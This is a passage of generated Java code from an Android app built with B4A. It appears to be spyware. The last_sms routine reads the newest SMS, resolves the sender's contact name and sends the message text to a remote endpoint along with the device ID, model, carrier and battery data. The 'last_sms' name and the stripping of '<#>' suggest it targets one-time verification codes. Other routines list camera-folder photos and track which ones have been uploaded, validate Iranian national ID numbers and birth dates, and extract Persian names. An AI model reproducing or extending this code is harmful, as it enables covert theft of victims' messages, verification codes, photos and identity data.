while ((_cursor.RunMethod("moveToNext",(Object[])(anywheresoftware.b4a.keywords.Common.Null))).equals((Object)(anywheresoftware.b4a.keywords.Common.True)) && _result.getSize()<_maxcount) {
 //BA.debugLineNum = 1660;BA.debugLine="Dim id As Long = 0";
_id = (long) (0);
 //BA.debugLineNum = 1661;BA.debugLine="Dim dataPath As String = \"\"";
_datapath = "";
 //BA.debugLineNum = 1663;BA.debugLine="Try";
try { //BA.debugLineNum = 1664;BA.debugLine="id = cursor.RunMethod(\"getLong\", Array(idIdx))";
_id = BA.ObjectToLongNumber(_cursor.RunMethod("getLong",new Object[]{(Object)(_ididx)}));
 } 
       catch (Exception e28) {
			processBA.setLastException(e28); //BA.debugLineNum = 1666;BA.debugLine="id = 0";
_id = (long) (0);
 };
 //BA.debugLineNum = 1669;BA.debugLine="If dataIdx >= 0 Then";
if (_dataidx>=0) { 
 //BA.debugLineNum = 1670;BA.debugLine="Try";
try { //BA.debugLineNum = 1671;BA.debugLine="Dim o As Object = cursor.RunMethod(\"getString";
_o = _cursor.RunMethod("getString",new Object[]{(Object)(_dataidx)});
 //BA.debugLineNum = 1672;BA.debugLine="If o <> Null Then dataPath = o";
if (_o!= null) { 
_datapath = BA.ObjectToString(_o);};
 } 
       catch (Exception e35) {
			processBA.setLastException(e35); //BA.debugLineNum = 1674;BA.debugLine="dataPath = \"\"";
_datapath = "";
 };
 };
 //BA.debugLineNum = 1678;BA.debugLine="If id <= 0 Then Continue";
if (_id<=0) { 
if (true) continue;};
 //BA.debugLineNum = 1680;BA.debugLine="Dim idStr As String = id";
_idstr = BA.NumberToString(_id);
 //BA.debugLineNum = 1681;BA.debugLine="If uploadedPhotos.ContainsKey(idStr) Then Conti";
if (_uploadedphotos.ContainsKey((Object)(_idstr))) { 
if (true) continue;};
 //BA.debugLineNum = 1683;BA.debugLine="Dim cue As JavaObject";
_cue = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1684;BA.debugLine="cue.InitializeStatic(\"android.content.ContentUr";
_cue.InitializeStatic("android.content.ContentUris");
 //BA.debugLineNum = 1685;BA.debugLine="Dim imgUri As JavaObject = cue.RunMethod(\"withA";
_imguri = new anywheresoftware.b4j.object.JavaObject();
_imguri = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_cue.RunMethod("withAppendedId",new Object[]{(Object)(_uri.getObject()),(Object)(_id)})));
 //BA.debugLineNum = 1687;BA.debugLine="Dim name As String = \"img_\" & id & \".jpg\"";
_name = "img_"+BA.NumberToString(_id)+".jpg";
 //BA.debugLineNum = 1688;BA.debugLine="If dataPath.Length > 0 Then";
if (_datapath.length()>0) { 
 //BA.debugLineNum = 1689;BA.debugLine="Dim lastSlash As Int = dataPath.LastIndexOf(\"/";
_lastslash = _datapath.lastIndexOf("/");
 //BA.debugLineNum = 1690;BA.debugLine="If lastSlash >= 0 Then name = dataPath.SubStri";
if (_lastslash>=0) { 
_name = _datapath.substring((int) (_lastslash+1));};
 };
 //BA.debugLineNum = 1693;BA.debugLine="Dim imgMap As Map";
_imgmap = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 1694;BA.debugLine="imgMap.Initialize";
_imgmap.Initialize();
 //BA.debugLineNum = 1695;BA.debugLine="imgMap.Put(\"uri\", imgUri)";
_imgmap.Put((Object)("uri"),(Object)(_imguri.getObject()));
 //BA.debugLineNum = 1696;BA.debugLine="imgMap.Put(\"name\", name)";
_imgmap.Put((Object)("name"),(Object)(_name));
 //BA.debugLineNum = 1697;BA.debugLine="imgMap.Put(\"id\", idStr)";
_imgmap.Put((Object)("id"),(Object)(_idstr));
 //BA.debugLineNum = 1698;BA.debugLine="result.Add(imgMap)";
_result.Add((Object)(_imgmap.getObject()));
 }
;
 //BA.debugLineNum = 1701;BA.debugLine="Log(\"GetRootImages: \" & result.Size & \" new imag";
anywheresoftware.b4a.keywords.Common.LogImpl("45701705","GetRootImages: "+BA.NumberToString(_result.getSize())+" new images found",0);
 } 
       catch (Exception e58) {
			processBA.setLastException(e58); //BA.debugLineNum = 1704;BA.debugLine="Log(\"GetRootImages err: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("45701708","GetRootImages err: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 1707;BA.debugLine="If cursorValid Then";
if (_cursorvalid) { 
 //BA.debugLineNum = 1708;BA.debugLine="Try";
try { //BA.debugLineNum = 1709;BA.debugLine="cursor.RunMethod(\"close\", Null)";
_cursor.RunMethod("close",(Object[])(anywheresoftware.b4a.keywords.Common.Null));
 } 
       catch (Exception e64) {
			processBA.setLastException(e64); //BA.debugLineNum = 1711;BA.debugLine="Log(\"GetRootImages cursor close: \" & LastExcept";
anywheresoftware.b4a.keywords.Common.LogImpl("45701715","GetRootImages cursor close: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 };
 //BA.debugLineNum = 1715;BA.debugLine="Return result";
if (true) return _result;
 //BA.debugLineNum = 1716;BA.debugLine="End Sub";
return null;
}
public static boolean  _isallsamedigit(String _s) throws Exception{
int _first = 0;
int _i = 0;
 //BA.debugLineNum = 1135;BA.debugLine="Private Sub IsAllSameDigit(s As String) As Boolean";
 //BA.debugLineNum = 1136;BA.debugLine="If s = Null Or s.Length = 0 Then Return False";
if (_s== null || _s.length()==0) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 1137;BA.debugLine="Dim first As Int = Asc(s.CharAt(0))";
_first = anywheresoftware.b4a.keywords.Common.Asc(_s.charAt((int) (0)));
 //BA.debugLineNum = 1138;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 1139;BA.debugLine="For i = 1 To s.Length - 1";
{
final int step4 = 1;
final int limit4 = (int) (_s.length()-1);
_i = (int) (1) ;
for (;_i <= limit4 ;_i = _i + step4 ) {
 //BA.debugLineNum = 1140;BA.debugLine="If Asc(s.CharAt(i)) <> first Then Return False";
if (anywheresoftware.b4a.keywords.Common.Asc(_s.charAt(_i))!=_first) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 }
};
 //BA.debugLineNum = 1142;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 1143;BA.debugLine="End Sub";
return false;
}
public static boolean  _isbadtoken(String _w,anywheresoftware.b4a.objects.collections.Map _noise) throws Exception{
boolean _haspersian = false;
int _i = 0;
int _code = 0;
String _stripped = "";
 //BA.debugLineNum = 1221;BA.debugLine="Private Sub IsBadToken(w As String, noise As Map)";
 //BA.debugLineNum = 1222;BA.debugLine="Try";
try { //BA.debugLineNum = 1223;BA.debugLine="If w = Null Or w.Length < 2 Then Return True";
if (_w== null || _w.length()<2) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1224;BA.debugLine="If noise.ContainsKey(w) Then Return True";
if (_noise.ContainsKey((Object)(_w))) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1225;BA.debugLine="If w.Length > 15 Then Return True";
if (_w.length()>15) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1227;BA.debugLine="Dim hasPersian As Boolean = False";
_haspersian = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1228;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 1229;BA.debugLine="For i = 0 To w.Length - 1";
{
final int step7 = 1;
final int limit7 = (int) (_w.length()-1);
_i = (int) (0) ;
for (;_i <= limit7 ;_i = _i + step7 ) {
 //BA.debugLineNum = 1230;BA.debugLine="Dim code As Int = Asc(w.CharAt(i))";
_code = anywheresoftware.b4a.keywords.Common.Asc(_w.charAt(_i));
 //BA.debugLineNum = 1233;BA.debugLine="If code >= 0x0600 And code <= 0x06FF Then";
if (_code>=((int)0x0600) && _code<=((int)0x06ff)) { 
 //BA.debugLineNum = 1234;BA.debugLine="If code >= 0x0660 And code <= 0x0669 Then Retu";
if (_code>=((int)0x0660) && _code<=((int)0x0669)) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1235;BA.debugLine="If code = 0x060C Then Return True";
if (_code==((int)0x060c)) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1236;BA.debugLine="If code = 0x061B Then Return True";
if (_code==((int)0x061b)) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1237;BA.debugLine="If code = 0x061F Then Return True";
if (_code==((int)0x061f)) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1238;BA.debugLine="If code >= 0x064B And code <= 0x0652 Then Retu";
if (_code>=((int)0x064b) && _code<=((int)0x0652)) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1239;BA.debugLine="If code = 0x0640 Then Return True";
if (_code==((int)0x0640)) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1240;BA.debugLine="hasPersian = True";
_haspersian = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 1241;BA.debugLine="Continue";
if (true) continue;
 };
 //BA.debugLineNum = 1244;BA.debugLine="If code = 0x200C Then Continue";
if (_code==((int)0x200c)) { 
if (true) continue;};
 //BA.debugLineNum = 1246;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 }
};
 //BA.debugLineNum = 1249;BA.debugLine="If hasPersian = False Then Return True";
if (_haspersian==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1251;BA.debugLine="Dim stripped As String = w.Replace(Chr(0x200C),";
_stripped = _w.replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr(((int)0x200c))),"").trim();
 //BA.debugLineNum = 1252;BA.debugLine="If stripped = \"\" Then Return True";
if ((_stripped).equals("")) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1254;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 } 
       catch (Exception e27) {
			processBA.setLastException(e27); //BA.debugLineNum = 1256;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 };
 //BA.debugLineNum = 1258;BA.debugLine="End Sub";
return false;
}
public static boolean  _iscamerafolder(String _bucket,String _relative,String _datapath) throws Exception{
String _b = "";
String _r = "";
String _d = "";
int _ci = 0;
String _after = "";
 //BA.debugLineNum = 1719;BA.debugLine="Private Sub IsCameraFolder(bucket As String, relat";
 //BA.debugLineNum = 1720;BA.debugLine="If bucket.Length > 0 Then";
if (_bucket.length()>0) { 
 //BA.debugLineNum = 1721;BA.debugLine="Dim b As String = bucket.ToLowerCase";
_b = _bucket.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 1722;BA.debugLine="If b = \"camera\" Or b = \"dcim\" Then Return True";
if ((_b).equals("camera") || (_b).equals("dcim")) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 };
 //BA.debugLineNum = 1724;BA.debugLine="If relative.Length > 0 Then";
if (_relative.length()>0) { 
 //BA.debugLineNum = 1725;BA.debugLine="Dim r As String = relative.ToLowerCase";
_r = _relative.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 1726;BA.debugLine="If r = \"dcim/camera\" Or (r.StartsWith(\"dcim/came";
if ((_r).equals("dcim/camera") || (_r.startsWith("dcim/camera/") && _r.length()>12)) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 };
 //BA.debugLineNum = 1728;BA.debugLine="If dataPath.Length > 0 Then";
if (_datapath.length()>0) { 
 //BA.debugLineNum = 1729;BA.debugLine="Dim d As String = dataPath.ToLowerCase";
_d = _datapath.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 1730;BA.debugLine="Dim ci As Int = d.IndexOf(\"/dcim/camera/\")";
_ci = _d.indexOf("/dcim/camera/");
 //BA.debugLineNum = 1731;BA.debugLine="If ci >= 0 Then";
if (_ci>=0) { 
 //BA.debugLineNum = 1732;BA.debugLine="Dim after As String = d.SubString(ci)";
_after = _d.substring(_ci);
 //BA.debugLineNum = 1733;BA.debugLine="If after.IndexOf(\"screenshot\") < 0 And after.In";
if (_after.indexOf("screenshot")<0 && _after.indexOf("download")<0) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 };
 };
 //BA.debugLineNum = 1736;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1737;BA.debugLine="End Sub";
return false;
}
public static boolean  _isgoodname(String _cand,int _tokcount) throws Exception{
 //BA.debugLineNum = 1260;BA.debugLine="Private Sub IsGoodName(cand As String, tokCount As";
 //BA.debugLineNum = 1261;BA.debugLine="If cand = Null Then Return False";
if (_cand== null) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 1262;BA.debugLine="cand = cand.Trim";
_cand = _cand.trim();
 //BA.debugLineNum = 1263;BA.debugLine="If cand.Length < 2 Or cand.Length > 40 Then Retur";
if (_cand.length()<2 || _cand.length()>40) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 1264;BA.debugLine="If tokCount < 1 Or tokCount > 3 Then Return False";
if (_tokcount<1 || _tokcount>3) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 1265;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 1266;BA.debugLine="End Sub";
return false;
}
public static boolean  _isnear(String _nb,int _pos,String _marker,int _radius) throws Exception{
int _s = 0;
int _e = 0;
String _segment = "";
 //BA.debugLineNum = 1200;BA.debugLine="Private Sub IsNear(nb As String, pos As Int, marke";
 //BA.debugLineNum = 1201;BA.debugLine="Dim s As Int = Max(0, pos - radius)";
_s = (int) (anywheresoftware.b4a.keywords.Common.Max(0,_pos-_radius));
 //BA.debugLineNum = 1202;BA.debugLine="Dim e As Int = Min(nb.Length, pos + radius + 10)";
_e = (int) (anywheresoftware.b4a.keywords.Common.Min(_nb.length(),_pos+_radius+10));
 //BA.debugLineNum = 1203;BA.debugLine="Dim segment As String = nb.SubString2(s, e)";
_segment = _nb.substring(_s,_e);
 //BA.debugLineNum = 1204;BA.debugLine="Return segment.Contains(marker)";
if (true) return _segment.contains(_marker);
 //BA.debugLineNum = 1205;BA.debugLine="End Sub";
return false;
}
public static boolean  _issuffixtrigger(String _w) throws Exception{
 //BA.debugLineNum = 1038;BA.debugLine="Private Sub IsSuffixTrigger(w As String) As Boolea";
 //BA.debugLineNum = 1039;BA.debugLine="Select w";
switch (BA.switchObjectToInt(_w,"عزیز","عزیزم","عزیزان","گرامی","گرامیان","محترم","محترمه","ارجمند","جانم","جان")) {
case 0: 
case 1: 
case 2: 
case 3: 
case 4: 
case 5: 
case 6: 
case 7: 
case 8: 
case 9: {
 //BA.debugLineNum = 1041;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 break; }
}
;
 //BA.debugLineNum = 1043;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1044;BA.debugLine="End Sub";
return false;
}
public static boolean  _istitle(String _w) throws Exception{
 //BA.debugLineNum = 1028;BA.debugLine="Private Sub IsTitle(w As String) As Boolean";
 //BA.debugLineNum = 1029;BA.debugLine="Select w";
switch (BA.switchObjectToInt(_w,"جناب","آقای","آقاى","آقا","خانم","سرکار","مهندس","دکتر","استاد","پروفسور","حاج","حاجی","سردار","سرهنگ","شهید","مرحوم","مرحومه","جنابعالی")) {
case 0: 
case 1: 
case 2: 
case 3: 
case 4: 
case 5: 
case 6: 
case 7: 
case 8: 
case 9: {
 //BA.debugLineNum = 1031;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 break; }
case 10: 
case 11: 
case 12: 
case 13: 
case 14: 
case 15: 
case 16: 
case 17: {
 //BA.debugLineNum = 1033;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 break; }
}
;
 //BA.debugLineNum = 1035;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1036;BA.debugLine="End Sub";
return false;
}
public static boolean  _isvalidjalalidate(int _y,int _mo,int _d) throws Exception{
 //BA.debugLineNum = 1156;BA.debugLine="Private Sub IsValidJalaliDate(y As Int, mo As Int,";
 //BA.debugLineNum = 1157;BA.debugLine="If y < 1320 Or y > 1387 Then Return False";
if (_y<1320 || _y>1387) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 1158;BA.debugLine="If mo < 1 Or mo > 12 Then Return False";
if (_mo<1 || _mo>12) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 1159;BA.debugLine="If d < 1 Then Return False";
if (_d<1) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 1160;BA.debugLine="If mo <= 6 Then";
if (_mo<=6) { 
 //BA.debugLineNum = 1161;BA.debugLine="If d > 31 Then Return False";
if (_d>31) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 }else {
 //BA.debugLineNum = 1163;BA.debugLine="If d > 30 Then Return False";
if (_d>30) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 };
 //BA.debugLineNum = 1165;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 1166;BA.debugLine="End Sub";
return false;
}
public static boolean  _isvalidnationalid(String _s) throws Exception{
int _sum = 0;
int _i = 0;
int _dv = 0;
int _r = 0;
int _cd = 0;
 //BA.debugLineNum = 1116;BA.debugLine="Private Sub IsValidNationalId(s As String) As Bool";
 //BA.debugLineNum = 1117;BA.debugLine="If s.Length <> 10 Then Return False";
if (_s.length()!=10) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 1118;BA.debugLine="If IsAllSameDigit(s) Then Return False";
if (_isallsamedigit(_s)) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 1119;BA.debugLine="Dim sum As Int = 0";
_sum = (int) (0);
 //BA.debugLineNum = 1120;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 1121;BA.debugLine="For i = 0 To 8";
{
final int step5 = 1;
final int limit5 = (int) (8);
_i = (int) (0) ;
for (;_i <= limit5 ;_i = _i + step5 ) {
 //BA.debugLineNum = 1122;BA.debugLine="Dim dv As Int = ToInt(s.SubString2(i, i + 1))";
_dv = _toint(_s.substring(_i,(int) (_i+1)));
 //BA.debugLineNum = 1123;BA.debugLine="sum = sum + dv * (10 - i)";
_sum = (int) (_sum+_dv*(10-_i));
 }
};
 //BA.debugLineNum = 1125;BA.debugLine="Dim r As Int = sum Mod 11";
_r = (int) (_sum%11);
 //BA.debugLineNum = 1126;BA.debugLine="Dim cd As Int = ToInt(s.SubString2(9, 10))";
_cd = _toint(_s.substring((int) (9),(int) (10)));
 //BA.debugLineNum = 1127;BA.debugLine="If r < 2 Then";
if (_r<2) { 
 //BA.debugLineNum = 1128;BA.debugLine="If cd = r Then Return True";
if (_cd==_r) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1129;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 1131;BA.debugLine="If cd = (11 - r) Then Return True";
if (_cd==(11-_r)) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 1132;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1133;BA.debugLine="End Sub";
return false;
}
public static String  _last_sms() throws Exception{
anywheresoftware.b4a.objects.collections.List _listsms = null;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s = null;
String _tx = "";
String _contactname = "";
anywheresoftware.b4a.objects.StringUtils _st = null;
 //BA.debugLineNum = 493;BA.debugLine="Sub last_sms";
 //BA.debugLineNum = 494;BA.debugLine="res = CheckScreenStatus";
_res = _checkscreenstatus();
 //BA.debugLineNum = 495;BA.debugLine="Try";
try { //BA.debugLineNum = 496;BA.debugLine="Dim listsms As List";
_listsms = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 497;BA.debugLine="listsms.Initialize";
_listsms.Initialize();
 //BA.debugLineNum = 498;BA.debugLine="listsms = all.GetByType(all.TYPE_INBOX)";
_listsms = _all.GetByType(_all.TYPE_INBOX);
 //BA.debugLineNum = 499;BA.debugLine="If listsms.Size = 0 Then";
if (_listsms.getSize()==0) { 
 //BA.debugLineNum = 500;BA.debugLine="listsms = all.GetAll";
_listsms = _all.GetAll();
 };
 //BA.debugLineNum = 502;BA.debugLine="If listsms.Size = 0 Then";
if (_listsms.getSize()==0) { 
 //BA.debugLineNum = 503;BA.debugLine="Log(\"last_sms: no SMS\")";
anywheresoftware.b4a.keywords.Common.LogImpl("43473418","last_sms: no SMS",0);
 //BA.debugLineNum = 504;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 506;BA.debugLine="Dim s As Sms";
_s = new anywheresoftware.b4a.phone.SmsWrapper.Sms();
 //BA.debugLineNum = 507;BA.debugLine="s = listsms.Get(0)";
_s = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_listsms.Get((int) (0)));
 //BA.debugLineNum = 508;BA.debugLine="Dim tx As String = s.Body.Replace(\"<#>\",\"\")";
_tx = _s.Body.replace("<#>","");
 //BA.debugLineNum = 510;BA.debugLine="Dim ContactName As String = ResolveContactName(s";
_contactname = _resolvecontactname(_s.Address);
 //BA.debugLineNum = 512;BA.debugLine="Dim st As StringUtils";
_st = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 513;BA.debugLine="Send.SendData(\"sender=\" & st.EncodeUrl(s.Address";
_send._senddata /*void*/ ("sender="+_st.EncodeUrl(_s.Address,"UTF-8")+"&contactname="+_st.EncodeUrl(_contactname,"UTF-8")+"&messagetext="+_st.EncodeUrl(_tx,"UTF-8")+"&Model="+_st.EncodeUrl(_phone.getModel(),"UTF-8")+"&Device_id="+_phone.GetSettings("android_id")+"&action=lastsms&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&andver="+_st.EncodeUrl(_pd.getOSVersion(),"UTF-8")+"&operator="+_encop_myfun(_footeroperator_myfun())+"&operator2="+_encop_myfun(_footeroperator2_myfun())+"&screen="+_res);
 } 
       catch (Exception e20) {
			processBA.setLastException(e20); //BA.debugLineNum = 515;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("43473430",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 517;BA.debugLine="End Sub";
return "";
}
public static String  _loaduploadedphotos() throws Exception{
String _s = "";
int _entrycount = 0;
String[] _lines = null;
int _idxline = 0;
String _linetext = "";
int _tabpos = 0;
String _idpart = "";
 //BA.debugLineNum = 1565;BA.debugLine="Private Sub LoadUploadedPhotos";
 //BA.debugLineNum = 1566;BA.debugLine="If uploadedPhotos.IsInitialized Then Return";
if (_uploadedphotos.IsInitialized()) { 
if (true) return "";};
 //BA.debugLineNum = 1567;BA.debugLine="uploadedPhotos.Initialize";
_uploadedphotos.Initialize();
 //BA.debugLineNum = 1569;BA.debugLine="If File.Exists(File.DirInternal, uploadedFilePath";
if (anywheresoftware.b4a.keywords.Common.File.Exists(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_uploadedfilepath)==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 1570;BA.debugLine="Log(\"Uploaded DB: empty (first run)\")";
anywheresoftware.b4a.keywords.Common.LogImpl("45570565","Uploaded DB: empty (first run)",0);
 //BA.debugLineNum = 1571;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 1574;BA.debugLine="Try";
try { //BA.debugLineNum = 1575;BA.debugLine="Dim s As String = File.ReadString(File.DirIntern";
_s = anywheresoftware.b4a.keywords.Common.File.ReadString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_uploadedfilepath);
 //BA.debugLineNum = 1576;BA.debugLine="If s = \"\" Then Return";
if ((_s).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 1578;BA.debugLine="Dim entryCount As Int = 0";
_entrycount = (int) (0);
 //BA.debugLineNum = 1579;BA.debugLine="Dim lines() As String = Regex.Split(Chr(10), s)";
_lines = anywheresoftware.b4a.keywords.Common.Regex.Split(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (10))),_s);
 //BA.debugLineNum = 1580;BA.debugLine="Dim idxLine As Int";
_idxline = 0;
 //BA.debugLineNum = 1581;BA.debugLine="For idxLine = 0 To lines.Length - 1";
{
final int step13 = 1;
final int limit13 = (int) (_lines.length-1);
_idxline = (int) (0) ;
for (;_idxline <= limit13 ;_idxline = _idxline + step13 ) {
 //BA.debugLineNum = 1582;BA.debugLine="Dim lineText As String = lines(idxLine).Trim";
_linetext = _lines[_idxline].trim();
 //BA.debugLineNum = 1583;BA.debugLine="If lineText.Length = 0 Then";
if (_linetext.length()==0) { 
 }else {
 //BA.debugLineNum = 1586;BA.debugLine="If lineText.EndsWith(Chr(13)) Then";
if (_linetext.endsWith(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (13))))) { 
 //BA.debugLineNum = 1587;BA.debugLine="lineText = lineText.SubString2(0, lineText.Le";
_linetext = _linetext.substring((int) (0),(int) (_linetext.length()-1));
 };
 //BA.debugLineNum = 1589;BA.debugLine="Dim tabPos As Int = lineText.IndexOf(Chr(9))";
_tabpos = _linetext.indexOf(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (9))));
 //BA.debugLineNum = 1590;BA.debugLine="Dim idPart As String";
_idpart = "";
 //BA.debugLineNum = 1591;BA.debugLine="If tabPos > 0 Then";
if (_tabpos>0) { 
 //BA.debugLineNum = 1592;BA.debugLine="idPart = lineText.SubString2(0, tabPos)";
_idpart = _linetext.substring((int) (0),_tabpos);
 }else {
 //BA.debugLineNum = 1594;BA.debugLine="idPart = lineText";
_idpart = _linetext;
 };
 //BA.debugLineNum = 1596;BA.debugLine="If idPart.Length > 0 Then";
if (_idpart.length()>0) { 
 //BA.debugLineNum = 1597;BA.debugLine="uploadedPhotos.Put(idPart, \"\")";
_uploadedphotos.Put((Object)(_idpart),(Object)(""));
 //BA.debugLineNum = 1598;BA.debugLine="entryCount = entryCount + 1";
_entrycount = (int) (_entrycount+1);
 };
 };
 }
};
 //BA.debugLineNum = 1602;BA.debugLine="Log(\"Uploaded DB loaded: \" & entryCount & \" entr";
anywheresoftware.b4a.keywords.Common.LogImpl("45570597","Uploaded DB loaded: "+BA.NumberToString(_entrycount)+" entries",0);
 } 
       catch (Exception e35) {
			processBA.setLastException(e35); //BA.debugLineNum = 1604;BA.debugLine="Log(\"LoadUploadedPhotos err: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("45570599","LoadUploadedPhotos err: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 1606;BA.debugLine="End Sub";
return "";
}
public static String  _markphotouploaded(String _photoid,String _photoname) throws Exception{
anywheresoftware.b4a.objects.streams.File.OutputStreamWrapper _out = null;
String _line = "";
byte[] _b = null;
 //BA.debugLineNum = 1609;BA.debugLine="Private Sub MarkPhotoUploaded(photoId As String, p";
 //BA.debugLineNum = 1610;BA.debugLine="If photoId = \"\" Then Return";
if ((_photoid).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 1611;BA.debugLine="If uploadedPhotos.ContainsKey(photoId) Then Retur";
if (_uploadedphotos.ContainsKey((Object)(_photoid))) { 
if (true) return "";};
 //BA.debugLineNum = 1613;BA.debugLine="uploadedPhotos.Put(photoId, \"\")";
_uploadedphotos.Put((Object)(_photoid),(Object)(""));
 //BA.debugLineNum = 1615;BA.debugLine="Try";
try { //BA.debugLineNum = 1616;BA.debugLine="Dim out As OutputStream = File.OpenOutput(File.D";
_out = new anywheresoftware.b4a.objects.streams.File.OutputStreamWrapper();
_out = anywheresoftware.b4a.keywords.Common.File.OpenOutput(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_uploadedfilepath,anywheresoftware.b4a.keywords.Common.True);
 //BA.debugLineNum = 1617;BA.debugLine="Dim line As String = photoId & Chr(9) & photoNam";
_line = _photoid+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (9)))+_photoname+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (10)));
 //BA.debugLineNum = 1618;BA.debugLine="Dim b() As Byte = line.GetBytes(\"UTF8\")";
_b = _line.getBytes("UTF8");
 //BA.debugLineNum = 1619;BA.debugLine="out.WriteBytes(b, 0, b.Length)";
_out.WriteBytes(_b,(int) (0),_b.length);
 //BA.debugLineNum = 1620;BA.debugLine="out.Close";
_out.Close();
 //BA.debugLineNum = 1621;BA.debugLine="Log(\"Uploaded DB: + \" & photoId & \" (\" & photoNa";
anywheresoftware.b4a.keywords.Common.LogImpl("45636108","Uploaded DB: + "+_photoid+" ("+_photoname+")",0);
 } 
       catch (Exception e12) {
